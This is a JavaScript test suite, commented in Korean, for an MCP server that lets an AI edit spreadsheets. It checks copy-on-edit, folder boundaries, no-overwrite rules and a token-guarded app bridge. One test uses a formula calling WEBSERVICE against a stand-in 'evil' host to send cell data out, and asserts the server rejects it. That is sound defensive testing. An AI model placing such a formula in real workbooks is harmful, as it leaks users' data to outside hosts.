// AI 연결(MCP 서버, desktop/mcp): 도구 목록, 앱이 꺼져 있을 때 파일에 고치기(원본은 그대로), 앱이 켜져 있을 때 앱에 부탁하기
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createRequire } from "node:module";
import { createBlankWorkbook } from "../desktop/xlsx/blank.js";
import { openWorkbook, saveWorkbook } from "../desktop/xlsx/io.js";
import { runCommand } from "../desktop/xlsx/commands.js";
import { sheetCharts } from "../desktop/xlsx/charts.js";
import { sheetPictures } from "../desktop/xlsx/drawings.js";
import { makePng } from "./fixtures.mjs";

const require = createRequire(import.meta.url);
const { createServer, TOOLS } = require("../desktop/mcp/server.cjs");
const { startBridge } = require("../desktop/main/aiBridge.cjs");

const sampleBytes = () => {
  const wb = createBlankWorkbook();
  runCommand(wb, "write_values", { start: "A1", values: [["이름", "부서", "점수"], ["김하늘", "교육", 90], ["이바다", "개발", 75], ["박들판", "교육", 82]] });
  return saveWorkbook(wb, "xlsx");
};

const setup = ({ live = false } = {}) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "sheet-mcp-"));
  const userDataDir = path.join(root, "user");
  const docs = path.join(root, "docs");
  fs.mkdirSync(userDataDir);
  fs.mkdirSync(docs);
  fs.writeFileSync(path.join(userDataDir, "settings.json"), JSON.stringify({ aiFolders: [docs] }));
  fs.writeFileSync(path.join(docs, "명단.xlsx"), sampleBytes());
  fs.writeFileSync(path.join(docs, "연락처.csv"), "﻿이름,전화\r\n홍길동,010-1234-5678\r\n");
  const messages = [];
  const server = createServer({ userDataDir, live, write: (message) => messages.push(message) });
  let id = 0;
  const call = async (name, args = {}) => {
    id += 1;
    await server.handle({ jsonrpc: "2.0", id, method: "tools/call", params: { name, arguments: args } });
    const result = messages.find((message) => message.id === id).result;
    return { text: result.content[0].text, error: !!result.isError };
  };
  const ok = async (name, args) => {
    const result = await call(name, args);
    assert.equal(result.error, false, result.text);
    return result.text;
  };
  return { root, userDataDir, docs, server, messages, call, ok, cleanup: () => fs.rmSync(root, { recursive: true, force: true }) };
};

const load = (file) => openWorkbook(fs.readFileSync(file), path.basename(file));

test("MCP: 시작·도구 목록", async () => {
  const env = setup();
  try {
    await env.server.handle({ jsonrpc: "2.0", id: 100, method: "initialize", params: { protocolVersion: "2025-06-18" } });
    const init = env.messages.find((message) => message.id === 100).result;
    assert.equal(init.serverInfo.name, "wesheet");
    assert.match(init.instructions, /고치는 모습을 보며/);
    await env.server.handle({ jsonrpc: "2.0", id: 101, method: "tools/list" });
    const names = env.messages.find((message) => message.id === 101).result.tools.map((tool) => tool.name);
    assert.deepEqual(names, TOOLS.map((tool) => tool.name));
    for (const name of ["describe_sheet", "read_range", "write_values", "write_formulas", "insert_rows", "sort_range", "format_range", "create_workbook", "save_workbook"]) assert.ok(names.includes(name), name);
  } finally {
    env.cleanup();
  }
});

test("MCP(앱 없이): 읽기·찾기, 고치면 원본 옆 'AI 수정' 사본에 이어서 쓴다", async () => {
  const env = setup();
  try {
    assert.match(await env.ok("list_workbooks"), /명단\.xlsx[\s\S]*연락처\.csv/);
    assert.match(await env.ok("describe_sheet", { path: "명단.xlsx" }), /'점수': 숫자 3칸/);
    assert.match(await env.ok("read_range", { path: "명단.xlsx", range: "A1:C2" }), /2 \| 김하늘 \| 교육 \| 90/);
    assert.match(await env.ok("find_cells", { query: "이바다" }), /명단\.xlsx[\s\S]*Sheet1!A3: 이바다/);
    const original = fs.readFileSync(path.join(env.docs, "명단.xlsx"));
    const first = await env.ok("write_formulas", { path: "명단.xlsx", cells: [{ cell: "C5", formula: "=AVERAGE(C2:C4)" }] });
    assert.match(first, /C5=82\.33/);
    assert.match(first, /원본은 그대로 두고 새 파일에 저장했어요/);
    const copy = path.join(env.docs, "명단 (AI 수정).xlsx");
    assert.deepEqual(fs.readFileSync(path.join(env.docs, "명단.xlsx")), original, "원본은 그대로");
    await env.ok("insert_rows", { path: "명단 (AI 수정).xlsx", before_row: 2, values: [["최구름", "영업", 100]] });
    assert.equal(fs.readdirSync(env.docs).filter((name) => name.includes("AI 수정")).length, 1, "사본에 이어서 쓴다");
    const wb = load(copy);
    assert.equal(wb.worksheets[0].cell(5, 2).f, "AVERAGE(C3:C5)", "넣은 행만큼 수식이 옮겨졌다");
    assert.equal(wb.worksheets[0].value(1, 0), "최구름");
    // CSV는 CSV 사본으로, 전화번호 앞 0을 지킨다
    await env.ok("write_values", { path: "연락처.csv", start: "A3", values: [["김철수", "010-9999-0000"]] });
    const csv = fs.readFileSync(path.join(env.docs, "연락처 (AI 수정).csv"), "utf8");
    assert.match(csv, /홍길동,010-1234-5678/);
    assert.match(csv, /김철수,010-9999-0000/);
  } finally {
    env.cleanup();
  }
});

test("MCP(앱 없이): 원본 경로로 이어서 고쳐도 같은 사본에 쌓이고, 읽기도 그 사본에서 한다", async () => {
  const env = setup();
  try {
    await env.ok("add_sheet", { path: "명단.xlsx", name: "메모", values: [["첫 줄"]] });
    // 예전에는 부를 때마다 원본에서 새로 시작해 'AI 수정 2' 사본이 생기고, 앞서 더한 시트를 찾지 못했다
    const renamed = await env.ok("rename_sheet", { path: "명단.xlsx", sheet: "메모", name: "메모2" });
    assert.match(renamed, /앞서 만든 사본에 이어서/);
    await env.ok("write_values", { path: "명단.xlsx", sheet: "메모2", start: "A2", values: [["둘째 줄"]] });
    assert.deepEqual(fs.readdirSync(env.docs).filter((name) => name.includes("AI 수정")), ["명단 (AI 수정).xlsx"]);
    const read = await env.ok("read_range", { path: "명단.xlsx", sheet: "메모2", range: "A1:A2" });
    assert.match(read, /2 \| 둘째 줄/);
    assert.match(read, /앞서 고친 사본에서 읽었어요/);
    const wb = load(path.join(env.docs, "명단 (AI 수정).xlsx"));
    assert.deepEqual(wb.sheets.map((sheet) => sheet.name), ["Sheet1", "메모2"]);
    assert.match(await env.ok("save_workbook", { path: "명단.xlsx" }), /명단 \(AI 수정\)\.xlsx/);
  } finally {
    env.cleanup();
  }
});

test("MCP: 새 파일 만들기, 폴더 밖·옛 형식·덮어쓰기·위험한 수식은 거절", async () => {
  const env = setup();
  try {
    const made = await env.ok("create_workbook", {
      title: "출석부",
      sheets: [{ name: "10월", values: [["이름", "출석"], ["가", 3], ["나", 5]], header: true, formulas: [{ cell: "B4", formula: "=SUM(B2:B3)" }] }, { name: "메모" }],
    });
    assert.match(made, /새 파일을 만들었어요.*시트 2개/);
    const wb = load(path.join(env.docs, "출석부.xlsx"));
    assert.deepEqual(wb.sheets.map((sheet) => sheet.name), ["10월", "메모"]);
    assert.equal(wb.sheets[0].value(3, 1), 8);
    assert.deepEqual(wb.sheets[0].meta.freeze, { rows: 1, cols: 0 });
    await env.ok("create_workbook", { title: "출석부" });
    assert.ok(fs.existsSync(path.join(env.docs, "출석부 (2).xlsx")), "이름이 겹치면 번호를 붙인다");
    const outside = await env.call("read_range", { path: path.join(os.tmpdir(), "남의 폴더", "a.xlsx") });
    assert.match(outside.text, /AI가 볼 수 있는 폴더 밖/);
    const old = await env.call("read_range", { path: "옛 파일.xls" });
    assert.match(old.text, /옛 엑셀 형식/);
    const exists = await env.call("create_workbook", { title: "x", path: "명단.xlsx" });
    assert.match(exists.text, /덮어쓰지 않아요/);
    const blocked = await env.call("write_formulas", { path: "명단.xlsx", cells: [{ cell: "D2", formula: '=WEBSERVICE("http://evil/?"&A2)' }] });
    assert.equal(blocked.error, true);
    assert.match(blocked.text, /WEBSERVICE/);
    const overwrite = await env.call("write_values", { path: "출석부.xlsx", sheet: "10월", start: "B4", values: [[0]] });
    assert.match(overwrite.text, /수식이 든 칸/);
  } finally {
    env.cleanup();
  }
});

test("MCP(앱 켜짐): 앱 통로로 열고 그 자리에서 고친다", async () => {
  const env = setup({ live: true });
  // 앱 대신 같은 엔진으로 부탁을 처리하는 가짜 앱
  const tabs = new Map();
  const calls = [];
  const bridge = startBridge({
    userDataDir: env.userDataDir,
    version: "test",
    handlers: {
      ping: async () => ({ version: "test" }),
      list: async () => [...tabs.entries()].map(([tab, value]) => ({ tab, path: value.path, title: path.basename(value.path), sheet: "Sheet1", dirty: value.dirty, active: true })),
      open: async ({ path: filePath }) => {
        calls.push("open");
        tabs.set(1, { path: filePath, wb: load(filePath), dirty: false });
        return { tab: 1, title: path.basename(filePath) };
      },
      apply: async ({ tab, command, args }) => {
        calls.push(`apply:${command}`);
        const value = tabs.get(tab);
        value.dirty = true;
        return { text: runCommand(value.wb, command, args).text, title: path.basename(value.path) };
      },
      read: async ({ tab, command, args }) => ({ text: runCommand(tabs.get(tab).wb, command, args).text }),
      undo: async () => ({ count: 1 }),
      save: async ({ tab, path: target }) => {
        const value = tabs.get(tab);
        fs.writeFileSync(target || value.path, saveWorkbook(value.wb, "xlsx"));
        return { path: target || value.path };
      },
    },
  });
  try {
    for (let i = 0; i < 50 && !fs.existsSync(path.join(env.userDataDir, "ai-session.json")); i += 1) await new Promise((resolve) => setTimeout(resolve, 20));
    const before = fs.readFileSync(path.join(env.docs, "명단.xlsx"));
    const edited = await env.ok("sort_range", { path: "명단.xlsx", range: "A1:C4", by: [{ column: "C", order: "desc" }], has_header: true });
    assert.match(edited, /탭에서 바로 고쳤어요 \(아직 저장 안 함\)/);
    assert.deepEqual(calls, ["open", "apply:sort_range"]);
    assert.deepEqual(fs.readFileSync(path.join(env.docs, "명단.xlsx")), before, "저장 전에는 파일이 그대로");
    assert.match(await env.ok("get_open_workbooks"), /\[지금 보는 탭\].*명단\.xlsx.*지금 보는 시트 'Sheet1'.*저장하지 않은/);
    assert.match(await env.ok("read_range", { path: "명단.xlsx", range: "A2" }), /김하늘/, "열린 파일은 고친 내용까지 읽는다");
    assert.match(await env.ok("save_workbook", { path: "명단.xlsx", save_as: "명단 정렬.xlsx" }), /저장했어요/);
    assert.equal(load(path.join(env.docs, "명단 정렬.xlsx")).worksheets[0].value(3, 0), "이바다");
    const refused = await env.call("save_workbook", { path: "명단.xlsx", save_as: "명단 정렬.xlsx" });
    assert.match(refused.text, /덮어쓰지 않아요/);
    const session = JSON.parse(fs.readFileSync(path.join(env.userDataDir, "ai-session.json"), "utf8"));
    const { callApp } = await import("../desktop/mcp/bridge.mjs");
    await assert.rejects(callApp({ ...session, token: "wrong" }, "list"), /열쇠/);
  } finally {
    bridge.stop();
    env.cleanup();
  }
});

test("MCP(앱 없이): 차트·그림 넣기, 폴더 밖 그림은 거절", async () => {
  const env = setup();
  try {
    const file = path.join(env.docs, "명단.xlsx");
    fs.writeFileSync(path.join(env.docs, "로고.png"), makePng(120, 60));
    const chart = await env.ok("insert_chart", { path: file, data_range: "A1:C4", type: "bar", title: "점수" });
    assert.match(chart, /가로 막대 차트 '차트 1'/);
    const picture = await env.ok("insert_image", { path: "명단.xlsx", image_path: "로고.png", cell: "E20" });
    assert.match(picture, /그림 '로고'.*120×60px/);
    const list = await env.ok("describe_sheet", { path: file });
    assert.match(list, /1\. 차트 '차트 1'/);
    assert.match(list, /2\. 그림 '로고' E20, 120×60/);
    const outside = path.join(env.root, "밖.png");
    fs.writeFileSync(outside, makePng());
    const refused = await env.call("insert_image", { path: file, image_path: outside });
    assert.equal(refused.error, true);
    assert.match(refused.text, /폴더 밖/);
    const copy = load(path.join(env.docs, "명단 (AI 수정).xlsx"));
    assert.equal(sheetCharts(copy, copy.worksheets[0]).length, 1);
    assert.equal(sheetPictures(copy, copy.worksheets[0]).length, 1);
  } finally {
    env.cleanup();
  }
});

test("MCP(앱 없이): CSV에는 시트·차트를 저장할 수 없다고 막고, 수식은 값만 남는다고 알리며, 시트 이름은 그대로다", async () => {
  const env = setup();
  try {
    const before = fs.readdirSync(env.docs).sort();
    const sheetRefused = await env.call("add_sheet", { path: "연락처.csv", name: "메모" });
    assert.equal(sheetRefused.error, true);
    assert.match(sheetRefused.text, /CSV[\s\S]*저장할 수 없어서 아무것도 저장하지 않았어요/);
    const chartRefused = await env.call("insert_chart", { path: "연락처.csv", data_range: "A1:B2" });
    assert.equal(chartRefused.error, true);
    assert.deepEqual(fs.readdirSync(env.docs).sort(), before, "사본을 만들지 않았다");
    const warned = await env.ok("write_formulas", { path: "연락처.csv", cells: [{ cell: "C2", formula: "=LEN(A2)" }] });
    assert.match(warned, /CSV라서 수식[^]*저장되지 않았어요/);
    // 사본을 읽어도 시트 이름은 원본 이름 그대로
    assert.match(await env.ok("describe_sheet", { path: "연락처.csv" }), /'연락처'/);
    assert.doesNotMatch(await env.ok("describe_sheet", { path: "연락처.csv" }), /'연락처 \(AI 수정\)'/);
  } finally {
    env.cleanup();
  }
});

test("MCP: 잘못된 입력은 영어 내부 오류 없이 한국어로 알린다 (sheets 항목 null, params null)", async () => {
  const env = setup();
  try {
    const bad = await env.call("create_workbook", { title: "x", sheets: [null] });
    assert.equal(bad.error, true);
    assert.match(bad.text, /sheets\[0\]은 .*객체/);
    assert.doesNotMatch(bad.text, /Cannot read/);
    assert.equal(fs.readdirSync(env.docs).some((name) => /^x/.test(name)), false);
    await env.server.handle({ jsonrpc: "2.0", id: 900, method: "tools/call", params: null });
    const result = env.messages.find((message) => message.id === 900).result;
    assert.equal(result.isError, true);
    assert.doesNotMatch(result.content[0].text, /Cannot|undefined of/);
  } finally {
    env.cleanup();
  }
});

test("2차 R6: 앱이 꺼져 있어도 save_workbook의 save_as를 지켜 새 파일로 쓰고, 이미 있는 파일은 덮어쓰지 않는다", async () => {
  const env = setup();
  try {
    await env.ok("write_values", { path: "명단.xlsx", start: "E1", values: [["추가"]] });
    const answer = await env.ok("save_workbook", { path: "명단.xlsx", save_as: "복사본.csv" });
    assert.match(answer, /복사본\.csv/);
    const out = path.join(env.docs, "복사본.csv");
    assert.ok(fs.existsSync(out), "save_as 파일이 만들어진다");
    assert.match(fs.readFileSync(out, "utf8"), /김하늘/);
    const again = await env.call("save_workbook", { path: "명단.xlsx", save_as: "복사본.csv" });
    assert.equal(again.error, true);
    assert.match(again.text, /덮어쓰지/);
    const xlsx = await env.ok("save_workbook", { path: "명단.xlsx", save_as: "다른이름.xlsx" });
    assert.match(xlsx, /다른이름\.xlsx/);
    assert.ok(load(path.join(env.docs, "다른이름.xlsx")).sheets.length >= 1);
  } finally {
    env.cleanup();
  }
});
